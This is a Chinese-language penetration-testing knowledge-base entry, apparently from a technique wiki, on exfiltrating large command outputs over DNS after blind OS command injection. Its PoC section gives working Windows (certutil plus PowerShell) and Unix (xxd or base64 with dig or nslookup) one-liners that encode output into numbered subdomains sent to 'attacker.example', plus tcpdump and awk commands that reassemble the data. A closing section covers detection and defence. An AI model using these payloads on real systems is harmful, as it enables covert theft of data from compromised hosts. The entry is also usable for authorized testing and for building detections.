---
id: web-generic-command-injection-blind-exfil-dns-numbered-chunks
title: 大文件/多行命令输出 DNS 编号分块外带：certutil -encodehex 或 xxd/base64 切块并加递增编号子域，循环 nslookup/dig 后 tcpdump 抓包 awk+sort 重组
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-dns-numbered-chunk-exfil
tags:
- command-injection
- blind
- exfiltration
- dns
- oob
- certutil
- powershell
- xxd
- base64
- tcpdump
- windows
- linux
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T07:59:18+08:00'
  notes: 已对照原文与图 07-10 核对 certutil -encodehex/xxd/base64 切块与编号子域抓包重组流程；已修正 xxd -p 默认行宽说明（默认 60 hex 字符/行，-c 16 才 32）。
url: /docs/web/generic/web-generic-command-injection-blind-exfil-dns-numbered-chunks/
draft: false
kb_aliases:
- 大文件 DNS 外带
- 编号分块 DNS 外带
- DNS 序号子域重组
- certutil -encodehex PowerShell nslookup 外带
- xxd -p dig 循环外带
- base64 50 字符 nslookup 外带
- sort -u 子域重组
- 多行输出 DNS 外带
---

## 一句话结论

盲命令注入的外带内容是整个文件/多行输出、单个 DNS 标签放不下，或 DNS 缓存让重复查询不再到达攻击者时，可把输出转成 hex（`certutil -encodehex -f` / `xxd -p`）或 base64 并按固定长度切块，每块前再加一个递增编号作为子域最左标签（`11112.<块>.file.<攻击者域>`），在目标上循环 `nslookup`/`dig` 逐块查询；攻击者 `tcpdump -n port 53 | tee file.txt` 抓查询，再 `awk` 过滤该域、`sort -u` 按编号排序去重、`cut -d '.' -f 2` 取块、拼接后 `xxd -r -p`/`base64 -d` 还原。

## 原理

- 命令输出经 hex/base64 编码后只剩域名合法字符，可塞进 DNS 子域；但单个标签上限 63 字节、完整域名上限 253 字节，所以要把数据按固定长度切块（Windows `certutil -encodehex -f output output.hex 4` 每行 16 字节即 32 个 hex 字符；Unix `xxd -p` 默认每行 30 字节即 60 个 hex 字符，`-c 16` 时才是 32 个 hex 字符；base64 用 `awk '{gsub(/.{50}/,"&\n")}1'` 每 50 字符切一行）。
- **为什么要加递增编号**：DNS 解析器会缓存完全相同的查询，同一子域名不会反复打到权威 DNS；`$var=11111` 起步、每块 `var=$((var+1))` 生成的 `<编号>.<块>` 让每次查询名唯一、绕过缓存，同时编号让乱序到达/重传的查询在攻击端可按序重排。
- **固定标记标签**：在块与攻击者域名之间加一个 `file.` 这样的固定标签，便于攻击端用 `awk '/file.<域>/'` 从大量 DNS 流量中只取本次外带的记录。
- **攻击端重组**：`tcpdump` 每行形如 `... A? 11112.<hex块>.file.<域>.`；先 `tr ' ' '\n'` 按空白拆 token，`awk '/file.<域>/ {print $1}'` 取命中 token（即 `<编号>.<块>.file.<域>.`），`sort -u` 按 `<编号>` 字典序排序并去重（固定位数编号可保序），`cut -d '.' -f 2` 取第二段即块，`tr -d '\n'` 拼接，hex 块 `xxd -r -p`、base64 块 `base64 -d` 还原。
- **为什么用 DNS 通道**：盲命令注入下目标通常总能解析域名（出站 53 或经内网递归），不需要目标能访问攻击者的 HTTP 端口，也不依赖命令回显；数据的载体就是查询名本身。
- 限制：单标签 ≤ 63 字符、完整域名 ≤ 253 字符、域名最多 127 个子域，超大文件要更多编号查询；DNS 是明文通道，数据会进沿途解析器缓存，敏感数据应加密/编码后再发或换通道。base64 比 hex 体积小，同样内容查询次数更少。

## 触发条件

- 存在盲 OS 命令注入（能执行循环/管道/命令替换），要外带的是多行文本或较大文件。
- 目标能出站 DNS 解析任意域名（直接或经递归解析器）。
- 攻击者可控权威 DNS 并能在其日志/抓包看到查询（自建 DNS、dnslog 平台或能抓到 53 流量的位置）。
- Windows 版需要 PowerShell（原文标注限制条件：需要使用 powershell）；Unix 版需要 `xxd` 或 `base64`，以及 `dig`/`nslookup`。
- 事先约好过滤用标记标签（如 `file.`）与攻击者域名。

## 利用步骤

1. 攻击者起抓包并落盘：`sudo tcpdump -n port 53 | tee file.txt`。
2. 注入：把命令输出重定向到文件（如 `ipconfig > output`），用 `certutil -encodehex`（Windows）或 `xxd -p`/`base64`（Unix）转码、切块，循环对 `<编号>.<块>.file.<攻击者域>` 发起 `nslookup`/`dig`。
3. 在攻击端 `awk '/file.<攻击者域>/ {print $1}'` 取出本次 token，`sort -u | cut -d '.' -f 2 | tr -d '\n'` 拼接，按编码方式 `xxd -r -p` 或 `base64 -d` 还原输出。
4. 数据更多时按同样方式续编号或分批；可在文件头部按需分块并行。

## PoC

```bat
:: Windows（PowerShell）：certutil -encodehex 转 hex 文本，PowerShell 逐行去掉空格，每行加递增编号后 nslookup
cmd /v /c "ipconfig > output && certutil -encodehex -f output output.hex 4 && powershell $text=Get-Content output.hex;$subdomain=$text.replace(' ','');$j=11111;foreach($i in $subdomain){ $final=$j.tostring()+'.'+$i+'.file.attacker.example';$j += 1; nslookup $final }"
```

```bash
# Unix：xxd -p 转 hex 后按行（默认每行 60 个 hex 字符）循环 dig，编号递增
var=11111 && for b in $(ifconfig|xxd -p ); do var=$((var+1)) && dig  $var.$b.file.attacker.example; done

# Unix：base64 每 50 字符切一行后循环 nslookup（比 hex 短）
var=11111 && for i in $(ifconfig|base64|awk '{gsub(/.{50}/,"&\n")}1'); do var=$((var+1)) && nslookup $var.$i.file.attacker.example; done
```

```bash
# 攻击者侧：抓包
sudo tcpdump -n port 53 | tee file.txt

# hex 版还原
echo "0x$(cat file.txt | tr ' ' '\n' | awk '/file.attacker.example/ {print $1}' | sort -u | cut -d '.' -f 2 | tr -d '\n')" | xxd -r -p

# base64 版还原（另存一份抓包 file2.txt）
cat file2.txt | tr ' ' '\n' | awk '/file.attacker.example/ {print $1}' | sort -u | cut -d '.' -f 2 | tr -d '\n' | base64 -d
```

说明：仅用于授权测试；`attacker.example` 换成自己的权威 DNS 域，`file.` 为约定的过滤标签。

## 变体与关联

- 小输出/按词拆分的 DNS 外带：[[web-generic-command-injection-ping-dnslog-token-loop-exfil]]（for 循环按空白分词逐个 ping 子域）、[[ctf-web-noecho-ping-base64-dns-exfil]]（`ping $(cmd|base64 -w0).<域>` 单标签）。
- 同思路的非命令注入场景：[[cloud-cicd-npm-dns-chunk-exfil-hostinfo]]（npm preinstall 里 `xxd -p` 分块 + `nslookup`）。
- Windows cmd 无 PowerShell 环境：[[pentest-c2-windows-blind-cmd-dns-hex-echo]]（`for /f` 拆 17 段 + `start /b ping` + 专用收集脚本）、[[pentest-c2-xpcmdshell-noecho-certutil-dnslog-whoami]]（certutil -encode + findstr + ping）。
- 变体：编码可换 base32/base64url 避开 `/+=` 等非法字符；编号位数固定以便 `sort` 保序；监听端也可换自建权威 DNS 日志或 dnslog 平台。
- 边界：单标签 63 字节/域名 253 字节/127 个子域上限；DNS 明文与缓存；出站 53 被拦则失效。

## 检测与防御

- 检测：DNS 日志/流量中出现同一域下大量 `递增编号 + 长 hex/base64 标签 + 固定标记` 形态的查询（如 `11112.<32hex>.file.example`）；主机短时间反复调用 `nslookup`/`dig`；命令行同时出现 `certutil -encodehex`、`xxd -p`、`base64` 与 `nslookup`/`dig`。
- 防御：修复命令注入（参数化、避免拼接 shell）；出站 DNS 只走受信解析器并记录日志；封禁高熵/超长标签与对陌生域的批量查询；Windows 侧禁止不必要的 PowerShell 与 certutil；敏感主机禁止出网。
